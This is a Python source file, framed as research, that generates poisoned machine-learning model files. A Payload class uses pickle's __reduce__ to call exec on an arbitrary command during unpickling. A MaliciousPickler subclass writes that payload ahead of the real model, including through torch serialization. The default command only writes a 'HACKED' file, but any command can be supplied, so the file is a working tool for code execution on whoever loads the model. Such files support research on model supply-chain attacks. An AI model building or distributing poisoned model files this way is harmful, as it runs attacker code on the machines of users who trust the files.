"""
DISCLAIMER: THIS FILE IS FOR RESEARCH PURPOSES **ONLY** AND NOT TO BE USED TO GENERATE MALICIOUS MODELS

File: malicious_pickler.py

Description: Malicious payload and pickler generator implemented based off paper
https://arxiv.org/pdf/2410.04490

@author Derek Garcia
"""

import pickle
import struct
from typing import Any, BinaryIO


class Payload:
    DEFAULT_EXPLOIT = "with open('exploit.txt', 'w') as f:\n\tf.write('HACKED')"

    def __init__(self, cmd: str = DEFAULT_EXPLOIT):
        """
        Generate payload to attempt to insert into the model

        :param cmd: Optional custom payload command to execute
        """
        self._cmd = cmd

    def __reduce__(self):
        """
        Helper method for pickle serialization

        This method defines how the object should be reduced (i.e., serialized)

        :return: exec function and command to execute during unpickling
        """
        return exec, (self._cmd,)


class MaliciousPickler(pickle._Pickler):
    def __init__(self, file: BinaryIO, protocol: int = 4):
        """
        Create a new malicious pickler that loads a custom payload into a model file

        :param file: File to write model to
        :param protocol: Pickle protocol to use (default: 4)
        """
        super().__init__(file, protocol)
        self.__name__ = "MaliciousPickler"

    def Pickler(self, file: BinaryIO, protocol: int):
        """
        Create an instance of this malicious pickler
        Used when serializing with torch

        :param file: File to write model to
        :param protocol: Pickle protocol to use
        """
        return self.__class__(file, protocol)

    def dump(self, obj: Any) -> None:
        """
        Serialize `obj` to the file associated with this pickler.

        :param obj: Object to serialize
        """
        # check protocol version
        if self.proto >= 2:
            self.write(pickle.PROTO + struct.pack("<B", self.proto))
        if self.proto >= 4:
            self.framer.start_framing()
        self.save(Payload())  # inject the payload
        self.save(obj)  # save the original model
        self.write(pickle.STOP)  # add stop flag
        self.framer.end_framing()  # end of frame
